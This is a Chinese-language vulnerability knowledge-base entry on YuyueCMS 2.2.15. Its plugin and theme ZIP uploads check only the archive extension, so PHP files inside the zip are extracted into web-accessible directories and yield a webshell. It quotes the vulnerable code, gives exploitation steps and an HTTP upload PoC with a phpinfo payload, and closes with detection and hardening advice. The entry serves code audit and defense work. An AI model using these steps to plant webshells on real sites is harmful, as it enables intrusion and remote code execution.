---
id: web-generic-file-upload-yuyuecms-plugin-theme-zip-unzip-webshell
title: 鱼跃CMS 后台插件/主题 ZIP 上传只校验 .zip 扩展名：解压后不校验包内文件，PHP 木马落 plugins/ 与 public/theme/ 直接 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: yuyuecms-admin-plugin-theme-zip-unzip-webshell
aliases:
- 鱼跃CMS 任意文件上传
- YuyueCMS pluginList 上传解压
- uploadtheme 解压 getshell
- 插件/主题 zip 上传解压
- Catfish isPost verification 绕过
tags:
- php
- cms
- yuyuecms
- file-upload
- zip
- webshell
- rce
- backend
- code-audit
cve: []
severity: high
confidence: high
status: draft
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: 鱼跃CMS 2.2.15（原文测试版本）
---

## 一句话结论

鱼跃CMS 后台的插件上传 `pluginList()` 与主题上传 `uploadtheme()` 只对上传文件做 `checkExt('zip')` 扩展名校验，随后用 `ZipArchive::extractTo` 解压并通过 `movePlugin`/`moveTheme` 移动到 `plugins/`、`public/theme/` 等 Web 可访问目录，压缩包内的 PHP 文件不经过任何类型或内容检查，上传含 PHP 木马的 zip 即 getshell。

## 原理

- **入口与鉴权**：后台控制器方法通过 `Catfish::isPost()` 判断 POST，内部要求携带 `verification` 参数并与登录后下发的固定值比对（登录页 HTML 中存在隐藏字段 `id="verification"`，如截图中的 32 位 hex）。因此需要管理员会话并从登录响应中提取该值。
- **插件上传 `pluginList()` 的核心逻辑**：
  ```php
  if(Catfish::isPost()) {
      $file = request()->file('file');
      if($file->checkExt('zip') === true) {
          $tempdatadir = ROOT_PATH . 'runtime' . DS . 'plugin';
          $this->delFolder($tempdatadir);
          $info = $file->move($tempdatadir, false);
          if($info) {
              $pluginFile = $tempdatadir . DS . $info->getSaveName();
              $tempdir = ROOT_PATH . 'runtime' . DS . 'transfer' . DS . 'plugin';
              if(!is_dir($tempdir)) { mkdir($tempdir, 0777, true); }
              $this->delFolder($tempdir);
              if(is_file($pluginFile)) {
                  $zip = new \ZipArchive();
                  if($zip->open($pluginFile, \ZipArchive::OVERWRITE | \ZipArchive::CREATE) === true) {
                      $zip->extractTo($tempdir);
                      $zip->close();
                      $this->movePlugin($tempdir);
                  }
              }
          }
      }
  }
  ```
  校验只发生在压缩包本身（扩展名 zip），`extractTo` 把包内所有条目原样解压，`movePlugin` 再把解压目录整体迁入插件目录；包内 `ss.php` 因此落到 `plugins/plugin/ss.php`，访问 http://host/plugins/plugin/ss.php 直接执行 phpinfo。
- **主题上传 `uploadtheme()` 同理**：同样 `checkExt('zip')` → `move` 到 `runtime/theme` → `extractTo($tempdir . DS . substr($fileName, 0, -4))` → `moveTheme($tempdir)`，木马落在 `public/theme/<主题名>/ss.php`，经 /public/theme/ss/ss.php 访问执行。
- **为什么成立**：文件类型检查针对的是外层压缩包，压缩后的 PHP 不暴露给扩展名/内容检测；服务端解压后既不校验条目扩展名也不限制解压目标，且目标目录处于 Web 根内可被 PHP 解析。这是「上传 zip 再解压」类绕过文件上传白名单的典型结构。

## 触发条件

- 持有管理员账号并能登录后台（原文环境：登录后进入 /admin/index/index.html）。
- 后台插件列表或主题上传功能可用；请求需附带登录响应 HTML 中的 `verification` 固定值。
- `plugins/`、`public/theme/` 等落点目录允许 Web 服务器解析 PHP（默认即满足）。

## 利用步骤

1. 登录后台，抓取登录后返回的 HTML，提取隐藏字段 `id="verification"` 的值（每个会话固定）。
2. 制作木马：本地写 `ss.php`（如 `<?php phpinfo(); ?>` 或一句话），压缩为 `ss.zip`；包内保持文件在压缩包根即可。
3. 进入「插件列表」页（/admin/index/pluginlist.html）点「上传插件」，提交 multipart 请求：文件字段名 `file`，文件名 `ss.zip`，并带 `verification` 参数；主题上传则走「主题」页的「上传主题」入口。
4. 上传成功后访问 /plugins/plugin/ss.php（插件）或 /public/theme/ss/ss.php（主题），phpinfo/木马执行即 RCE。

## PoC

```http
POST /yuyuecms_2.2.15/admin/index/pluginlist.html HTTP/1.1
Host: <target>
Cookie: <后台会话>
Content-Type: multipart/form-data; boundary=----x

------x
Content-Disposition: form-data; name="verification"

<登录页 HTML 中 verification 隐藏字段的值>
------x
Content-Disposition: form-data; name="file"; filename="ss.zip"
Content-Type: application/zip

<zip 内容：ss.php = <?php phpinfo(); ?>>
------x--
```

原文实测：插件路径 http://127.0.0.1/yuyuecms_2.2.15/plugins/plugin/ss.php 与主题路径 /public/theme/ss/ss.php 均回显 phpinfo。

## 变体与关联

- 同一家族：后台 ZIP 安装器/上传解压不校验包内文件，见 [[web-generic-file-upload-thinkphp-admin-upload-unzip-webshell]]（ThinkPHP 上传+任意解压）、[[web-generic-file-upload-cms-addon-info-php-zip-installer-rce]]（模板/模块安装只校验 info.php）、[[web-generic-file-upload-emlog-template-zip-header-php-rce]]。
- 变体：主题上传把解压目标拼为 `substr($fileName, 0, -4)`（去掉 .zip 的包名作为目录名），包名可控时同样影响落点；原文未测试 zip-slip 条目路径写法。
- 关联：鱼跃CMS 同批后台问题还有 deltheme 任意目录删除，见 [[web-generic-file-inclusion-yuyuecms-deltheme-name-traversal-directory-delete]]。

## 检测与防御

- 安装/上传类功能应把解压目录设在 Web 根之外，或在解压后校验每个条目的扩展名与相对路径（拒绝 php/phtml/htaccess 等可执行类型与 `../`），再按清单搬运文件。
- 上传目录与插件/主题目录禁止脚本执行（Nginx location、Apache RemoveHandler/php_admin_flag engine off）。
- 检测：后台 multipart 上传 zip 后紧跟 plugins/、public/theme/ 下新增 php 文件的写盘行为；zip 包内含 php 条目；对 `<upload>*.zip` 请求做审计与留存。
- 加固：后台账号强口令、限制后台访问来源；`verification` 这类固定令牌不能替代 CSRF token 与权限控制。
